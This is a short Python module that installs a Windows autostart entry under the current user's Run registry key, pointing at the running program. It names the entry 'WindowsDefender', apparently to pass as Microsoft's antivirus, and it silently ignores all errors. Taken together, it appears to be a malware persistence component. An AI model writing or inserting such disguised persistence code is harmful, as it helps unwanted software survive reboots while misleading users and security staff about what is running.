"""Windows autostart via HKCU Run registry key."""
import sys
import os


def setup_autostart():
    if sys.platform != "win32":
        return
    try:
        import winreg
        exe_path = os.path.abspath(
            sys.executable if getattr(sys, "frozen", False) else __file__
        )
        key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
        key_name = "WindowsDefender"

        try:
            key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_READ)
            winreg.QueryValueEx(key, key_name)
            winreg.CloseKey(key)
            return  # already present
        except FileNotFoundError:
            pass

        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, key_name, 0, winreg.REG_SZ, f'"{exe_path}"')
        winreg.CloseKey(key)
    except Exception:
        pass
